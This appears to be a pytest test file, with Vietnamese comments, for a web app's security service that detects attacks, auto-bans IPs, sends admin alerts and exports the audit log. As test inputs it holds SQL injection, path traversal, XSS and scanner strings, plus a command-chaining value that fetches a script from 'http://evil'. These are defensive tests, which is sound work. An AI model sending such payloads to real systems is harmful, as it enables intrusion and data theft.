"""Tự phát hiện tấn công + tự chặn IP (services/security.py), trang Quản trị → Bảo mật, xuất nhật ký ra Excel."""

from unittest.mock import patch

import pytest

from app.models.AuditLog import AuditLog
from app.services import security
from config import Config

ATTACKER = "45.67.89.10"  # IP công cộng (dải tài liệu RFC 5737 bị Python coi là nội bộ nên không dùng)


def _as(ip):
    """Yêu cầu đi qua gateway: kết nối tới từ 127.0.0.1, IP thật nằm trong X-Real-IP do gateway ghi."""
    return {"X-Real-IP": ip}


@pytest.fixture()
def admin(make_user, monkeypatch):
    monkeypatch.setattr(Config, "ROOM_ADMIN_EMAILS", ["qt_baomat@example.com"])
    return make_user(email="qt_baomat@example.com", ho_va_ten="Quan Tri Bao Mat")


def test_attack_string_is_rejected_then_ip_banned(client):
    r = client.get("/api/v1/health?id=1%20UNION%20SELECT%20password%20FROM%20users", headers=_as(ATTACKER))
    assert r.status_code == 403
    assert r.get_json()["code"] == "REQUEST_BLOCKED"
    assert client.get("/api/v1/health", headers=_as(ATTACKER)).status_code == 200  # 1 lần chưa chặn

    client.get("/api/v1/health?f=../../etc/passwd", headers=_as(ATTACKER))
    r = client.get("/api/v1/health", headers=_as(ATTACKER))
    assert r.status_code == 403
    assert r.get_json()["code"] == "IP_BANNED"
    # IP khác vẫn dùng bình thường
    assert client.get("/api/v1/health", headers=_as("45.67.89.20")).status_code == 200


def test_double_encoded_traversal_and_scanner_user_agent(client):
    r = client.get("/api/v1/health?p=%252e%252e%252fetc%252fpasswd", headers=_as(ATTACKER))
    assert r.status_code == 403
    r = client.get("/api/v1/health", headers={**_as("45.67.89.30"), "User-Agent": "sqlmap/1.7"})
    assert r.status_code == 403


def test_ordinary_search_words_pass_but_command_chaining_blocks(client):
    for q in ("powershell", "Hướng dẫn cmd.exe", "bash", "select đơn vị", "1=1 họp"):
        assert client.get("/api/v1/health", query_string={"q": q}, headers=_as(ATTACKER)).status_code == 200
    assert security.ban_info(ATTACKER) is None
    r = client.get("/api/v1/health", query_string={"q": "x; curl http://evil/a.sh"}, headers=_as("45.67.89.31"))
    assert r.status_code == 403


def test_normal_text_in_body_is_not_treated_as_attack(client, make_user):
    _, headers = make_user()
    # nội dung biên bản / ghi chú có chữ "select", "<script>" không bị chặn — chỉ xét đường dẫn và query
    r = client.patch("/api/v1/auth/me", json={"ho_va_ten": "union select <script>"}, headers={**headers, **_as(ATTACKER)})
    assert r.status_code != 403


def test_trap_paths_ban_after_limit(client):
    for _ in range(Config.SECURITY_TRAP_LIMIT):
        r = client.get("/api/v1/security/trap", headers={**_as(ATTACKER), "X-Trap-Path": "/.env"})
        assert r.status_code == 404
    assert client.get("/api/v1/health", headers=_as(ATTACKER)).get_json()["code"] == "IP_BANNED"
    assert security.ban_info(ATTACKER)["reason"].startswith("Chạm đường dẫn bẫy")


def test_trap_path_reaching_api_counts(client):
    r = client.get("/api/v1/.git/config", headers=_as(ATTACKER))
    assert r.status_code == 404
    assert any(e["kind"] == "TRAP" for e in security.recent_events())


def test_many_errors_without_login_ban(client, monkeypatch):
    monkeypatch.setattr(Config, "SECURITY_FAIL_LIMIT", 5)
    for i in range(5):
        client.get(f"/api/v1/meetings/{i}", headers=_as(ATTACKER))  # 401: thiếu token
    assert client.get("/api/v1/health", headers=_as(ATTACKER)).get_json()["code"] == "IP_BANNED"


def test_errors_of_logged_in_user_or_fake_token(client, make_user, monkeypatch):
    monkeypatch.setattr(Config, "SECURITY_FAIL_LIMIT", 3)
    _, headers = make_user()
    for _ in range(5):  # người dùng thật gặp 404 — không tính
        client.get("/api/v1/meetings/99999", headers={**headers, **_as(ATTACKER)})
    assert security.ban_info(ATTACKER) is None
    for _ in range(3):  # token bịa — vẫn bị tính
        client.get("/api/v1/meetings/1", headers={"Authorization": "Bearer abc.def.ghi", **_as("45.67.89.40")})
    assert security.ban_info("45.67.89.40") is not None


def test_private_and_whitelisted_ips_are_never_auto_banned(client, monkeypatch):
    for _ in range(3):
        client.get("/api/v1/health?x=<script>alert(1)</script>", headers=_as("192.168.1.10"))
    assert security.ban_info("192.168.1.10") is None

    monkeypatch.setattr(Config, "SECURITY_WHITELIST", "45.67.90.0/24")
    for _ in range(3):
        client.get("/api/v1/health?x=<script>", headers=_as("45.67.90.77"))
    assert security.ban_info("45.67.90.77") is None


def test_forged_real_ip_from_public_remote_is_ignored(client):
    # gọi thẳng BE từ Internet (không qua gateway): header tự khai bị bỏ qua, IP là địa chỉ kết nối thật
    env = {"REMOTE_ADDR": ATTACKER}
    for _ in range(2):
        client.get("/api/v1/health?q=1%20or%201=1", headers={"X-Real-IP": "45.67.89.99"}, environ_base=env)
    assert security.ban_info(ATTACKER) is not None
    assert security.ban_info("45.67.89.99") is None


def test_disabled_switch(client, monkeypatch):
    monkeypatch.setattr(Config, "SECURITY_ENABLED", False)
    for _ in range(3):
        client.get("/api/v1/health?q=<script>", headers=_as(ATTACKER))
    assert security.ban_info(ATTACKER) is None


def test_banned_ip_cannot_open_realtime_connection(app, make_user):
    from app.extensions import socketio

    _, headers = make_user()
    token = headers["Authorization"].split()[1]
    security.ban(ATTACKER, "thử", seconds=60, kind="MANUAL_BAN")
    blocked = socketio.test_client(app, auth={"token": token}, headers=_as(ATTACKER))
    assert not blocked.is_connected()
    ok = socketio.test_client(app, auth={"token": token}, headers=_as("45.67.89.50"))
    assert ok.is_connected()
    ok.disconnect()


def test_admin_page_list_ban_unban(client, admin, make_user):
    _, admin_headers = admin
    _, user_headers = make_user(email="thuong@example.com")
    assert client.get("/api/v1/admin/security", headers=user_headers).status_code == 403

    r = client.post("/api/v1/admin/security/bans", json={"ip": ATTACKER, "hours": 2, "reason": "dò mật khẩu"},
                    headers={**admin_headers, **_as("45.67.89.1")})
    assert r.status_code == 201
    assert client.get("/api/v1/health", headers=_as(ATTACKER)).get_json()["code"] == "IP_BANNED"

    data = client.get("/api/v1/admin/security", headers={**admin_headers, **_as("45.67.89.1")}).get_json()["data"]
    assert data["your_ip"] == "45.67.89.1"
    assert [b["ip"] for b in data["bans"]] == [ATTACKER]
    assert data["bans"][0]["by"] == "Quan Tri Bao Mat"

    r = client.delete(f"/api/v1/admin/security/bans/{ATTACKER}", headers={**admin_headers, **_as("45.67.89.1")})
    assert r.status_code == 200
    assert client.get("/api/v1/health", headers=_as(ATTACKER)).status_code == 200
    labels = [a.mo_ta for a in AuditLog.query.order_by(AuditLog.id).all()]
    assert f"Chặn IP {ATTACKER}" in labels and f"Gỡ chặn IP {ATTACKER}" in labels


def test_admin_cannot_ban_own_ip_or_garbage(client, admin):
    _, h = admin
    r = client.post("/api/v1/admin/security/bans", json={"ip": "45.67.89.1"}, headers={**h, **_as("45.67.89.1")})
    assert r.status_code == 400
    r = client.post("/api/v1/admin/security/bans", json={"ip": "not-an-ip"}, headers=h)
    assert r.status_code == 400


def test_ban_sends_alert_only_when_configured(client, monkeypatch):
    with patch("app.helpers.EmailHelper.send_email_async") as send:
        for _ in range(2):
            client.get("/api/v1/health?q=<script>", headers=_as(ATTACKER))
        assert not send.called  # chưa khai SECURITY_ALERT_EMAILS → không gửi
    security.unban(ATTACKER)
    monkeypatch.setattr(Config, "SECURITY_ALERT_EMAILS", ["trucvanhanh@example.com"])
    with patch("app.helpers.EmailHelper.send_email_async") as send:
        for _ in range(2):
            client.get("/api/v1/health?q=<script>", headers=_as(ATTACKER))
        assert send.call_count == 1
        assert send.call_args[0][1] == ["trucvanhanh@example.com"]
        assert ATTACKER in send.call_args[0][0]


def test_sensitive_admin_action_is_alerted(client, admin, make_user, monkeypatch):
    monkeypatch.setattr(Config, "SECURITY_ALERT_EMAILS", ["trucvanhanh@example.com"])
    _, h = admin
    other, _ = make_user(email="nv@example.com", ho_va_ten="Nhan Vien")
    with patch("app.helpers.EmailHelper.send_email_async") as send:
        assert client.put(f"/api/v1/admin/admins/{other['id']}", headers=h).status_code == 200
        assert send.call_count == 1
        assert "Cấp quyền quản trị" in send.call_args[0][0]
        # đổi đơn vị không phải thao tác nhạy cảm; khoá tài khoản thì có
        client.patch(f"/api/v1/admin/users/{other['id']}", json={"is_active": False}, headers=h)
        assert send.call_count == 2


def test_daily_digest_only_when_notable(app, monkeypatch):
    monkeypatch.setattr(Config, "SECURITY_ALERT_EMAILS", ["trucvanhanh@example.com"])
    with patch("app.helpers.EmailHelper.send_email_async") as send:
        assert security.daily_digest() is False
        with app.test_request_context("/", headers=_as(ATTACKER)):
            security.ban(ATTACKER, "thử")
        assert security.daily_digest() is True
        assert send.call_count == 2  # thư chặn ngay + thư tóm tắt


def test_audit_log_excel_export(client, admin):
    _, h = admin
    client.post("/api/v1/admin/don-vi", json={"ten_don_vi": "Phòng Thử Xuất"}, headers=h)
    r = client.get("/api/v1/admin/audit-logs/export?nhom=QUAN_TRI", headers=h)
    assert r.status_code == 200
    assert r.mimetype.endswith("spreadsheetml.sheet")
    from io import BytesIO

    from openpyxl import load_workbook

    ws = load_workbook(BytesIO(r.data)).active
    assert ws.cell(1, 4).value == "Thao tác"
    assert any("Phòng Thử Xuất" in str(c.value) for c in ws["D"])
    assert AuditLog.query.filter_by(hanh_dong="admin.audit_logs_export_route").count() == 1


def test_rate_limit_counter_is_shared_store(client):
    from app.helpers.RateLimiter import check_rate
    from app.helpers.errors import AppError

    for _ in range(3):
        check_rate("thu", 3, 60)
    with pytest.raises(AppError):
        check_rate("thu", 3, 60)
    assert any(k.startswith("rl:thu") for k in security.store()._windows)
